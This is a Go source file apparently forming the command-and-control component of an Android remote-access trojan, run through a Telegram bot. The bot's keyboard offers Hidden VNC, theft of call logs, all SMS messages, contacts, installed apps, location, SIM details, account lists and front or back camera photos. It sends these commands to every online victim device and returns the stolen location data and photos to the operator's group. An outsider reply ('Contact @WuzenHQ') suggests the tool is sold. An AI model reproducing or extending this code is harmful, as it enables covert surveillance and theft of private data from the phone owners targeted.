package c2

import (
	"context"
	"encoding/json"
	"fmt"
	"strings"
	"sync"
	"time"

	"github.com/go-telegram-bot-api/telegram-bot-api/v5"
	"github.com/rs/zerolog/log"
	"wuzengo/internal/config"
	"wuzengo/pkg/models"
)

// TelegramBot handles Telegram Bot API interactions for C2.
type TelegramBot struct {
	bot      *tgbotapi.BotAPI
	registry Registry
	config   *config.TelegramConfig
	keyboard tgbotapi.ReplyKeyboardMarkup
	mu       sync.Mutex
}

// BotInterface defines the interface for Telegram bot operations.
// This allows mocking in tests.
type BotInterface interface {
	StartPolling(ctx context.Context) error
	SendToMainGroup(text string) error
	SendLocation(chatID int64, lat, lon float64) error
	SendPhoto(chatID int64, photo []byte) error
	CreateForumTopic(name string) (int, error)
	Config() *config.TelegramConfig
}

// Config returns the Telegram config.
func (tb *TelegramBot) Config() *config.TelegramConfig {
	return tb.config
}

// NewTelegramBot creates a new TelegramBot instance.
func NewTelegramBot(cfg *config.TelegramConfig, reg Registry) (*TelegramBot, error) {
	bot, err := tgbotapi.NewBotAPI(cfg.MainToken)
	if err != nil {
		return nil, fmt.Errorf("create bot API: %w", err)
	}
	bot.Debug = false

	tb := &TelegramBot{
		bot:      bot,
		registry: reg,
		config:   cfg,
		keyboard: tgbotapi.NewReplyKeyboard(
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("🚀 Open Extended Control Panel"),
				tgbotapi.NewKeyboardButton("💻 Hidden VNC"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📃 Get Call Logs"),
				tgbotapi.NewKeyboardButton("📩 Get All Messages"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("👥 Get Contacts"),
				tgbotapi.NewKeyboardButton("📱 Get All Apps"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📍 Get Location"),
				tgbotapi.NewKeyboardButton("📶 Get SIM Info"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("📸 Front Camera"),
				tgbotapi.NewKeyboardButton("📸 Back Camera"),
			),
			tgbotapi.NewKeyboardButtonRow(
				tgbotapi.NewKeyboardButton("👤 Get Account List"),
				tgbotapi.NewKeyboardButton("🖥️ Get System Info"),
			),
		),
	}
	tb.keyboard.ResizeKeyboard = true
	tb.keyboard.OneTimeKeyboard = false
	return tb, nil
}

// StartPolling starts the Telegram bot polling loop.
func (tb *TelegramBot) StartPolling(ctx context.Context) error {
	u := tgbotapi.NewUpdate(0)
	u.Timeout = 60
	updates := tb.bot.GetUpdatesChan(u)

	for {
		select {
		case <-ctx.Done():
			return ctx.Err()
		case update := <-updates:
			if update.Message == nil {
				continue
			}
			tb.handleMessage(update.Message)
		}
	}
}

// handleMessage processes incoming Telegram messages.
func (tb *TelegramBot) handleMessage(msg *tgbotapi.Message) {
	// Only process messages from the main chat
	if msg.Chat.ID != tb.config.MainChatID {
		tb.bot.Send(tgbotapi.NewMessage(msg.Chat.ID, "✨ Contact @WuzenHQ"))
		return
	}

	text := strings.TrimSpace(msg.Text)
	if text == "" {
		return
	}

	// Map button text to command
	cmdType := mapButtonToCommandType(text)
	if cmdType == models.CmdUnknown {
		// Send unrecognized command response
		tb.sendKeyboard("⚠️ Unrecognized Command")
		return
	}

	// Special handling for "Open Extended Control Panel" and "Hidden VNC"
	if cmdType == models.CmdVNC || text == "🚀 Open Extended Control Panel" {
		// Send web dashboard URL
		dashboardURL := fmt.Sprintf("http://%s:%d", tb.config.MainToken[:10], 3000)
		msgConfig := tgbotapi.NewMessage(tb.config.MainChatID, fmt.Sprintf("🖥️ %s\n\nPlease click the button below to open.", text))
		msgConfig.ReplyMarkup = tgbotapi.NewInlineKeyboardMarkup(
			tgbotapi.NewInlineKeyboardRow(
				tgbotapi.NewInlineKeyboardButtonURL(text, dashboardURL),
			),
		)
		tb.bot.Send(msgConfig)
		return
	}

	// For other commands, queue to all online devices (broadcast)
	devices, err := tb.registry.ListDevices(context.Background())
	if err != nil {
		log.Printf("Failed to list devices: %v", err)
		return
	}

	for _, d := range devices {
		if d.Status == "online" {
			cmd := &models.Command{
				ID:        fmt.Sprintf("cmd-%d", time.Now().UnixNano()),
				DeviceID:  d.UUID,
				Type:      cmdType,
				CreatedAt: time.Now().Unix(),
				ExpiresAt: time.Now().Add(30 * time.Second).Unix(),
				Delivered: false,
			}
			if err := tb.registry.CreateCommand(context.Background(), cmd); err != nil {
				log.Printf("Failed to create command for device %s: %v", d.UUID, err)
			}
		}
	}

	// Send confirmation with keyboard
	tb.sendKeyboard(fmt.Sprintf("✅ Command queued: %s", text))
}

// mapButtonToCommandType maps keyboard button text to CommandType.
func mapButtonToCommandType(text string) models.CommandType {
	text = strings.TrimSpace(text)
	switch text {
	case "💻 Hidden VNC":
		return models.CmdVNC
	case "📃 Get Call Logs":
		return models.CmdCallLog
	case "📩 Get All Messages":
		return models.CmdAllSMS
	case "👥 Get Contacts":
		return models.CmdContacts
	case "📱 Get All Apps":
		return models.CmdApps
	case "📍 Get Location":
		return models.CmdLocation
	case "📶 Get SIM Info":
		return models.CmdSIMInfo
	case "📸 Front Camera":
		return models.CmdFrontCamera
	case "📸 Back Camera":
		return models.CmdBackCamera
	case "👤 Get Account List":
		return models.CmdAccounts
	case "🖥️ Get System Info":
		return models.CmdSystemInfo
	case "🚀 Open Extended Control Panel":
		return models.CmdUnknown // Handled specially
	default:
		return models.CmdUnknown
	}
}

// sendKeyboard sends a message with the command keyboard.
func (tb *TelegramBot) sendKeyboard(text string) {
	msg := tgbotapi.NewMessage(tb.config.MainChatID, text)
	msg.ReplyMarkup = tb.keyboard
	tb.bot.Send(msg)
}

// SendToMainGroup sends a text message to the main group.
func (tb *TelegramBot) SendToMainGroup(text string) error {
	msg := tgbotapi.NewMessage(tb.config.MainChatID, text)
	msg.ParseMode = tgbotapi.ModeHTML
	_, err := tb.bot.Send(msg)
	return err
}

// SendLocation sends a location to the main group.
func (tb *TelegramBot) SendLocation(chatID int64, lat, lon float64) error {
	loc := tgbotapi.NewLocation(chatID, lat, lon)
	_, err := tb.bot.Send(loc)
	return err
}

// SendPhoto sends a photo to the main group.
func (tb *TelegramBot) SendPhoto(chatID int64, photo []byte) error {
	file := tgbotapi.FileBytes{Name: "photo.jpg", Bytes: photo}
	msg := tgbotapi.NewPhoto(chatID, file)
	_, err := tb.bot.Send(msg)
	return err
}

// CreateForumTopic creates a new forum topic in the main group using raw API.
func (tb *TelegramBot) CreateForumTopic(name string) (int, error) {
	params := tgbotapi.Params{
		"chat_id": fmt.Sprintf("%d", tb.config.MainChatID),
		"name":    name,
	}
	resp, err := tb.bot.MakeRequest("createForumTopic", params)
	if err != nil {
		return 0, err
	}
	if !resp.Ok {
		return 0, fmt.Errorf("API error: %s", resp.Description)
	}

	// Parse the response to get the message_thread_id
	var result struct {
		MessageThreadID int `json:"message_thread_id"`
	}
	if err := json.Unmarshal(resp.Result, &result); err != nil {
		return 0, err
	}
	return result.MessageThreadID, nil
}
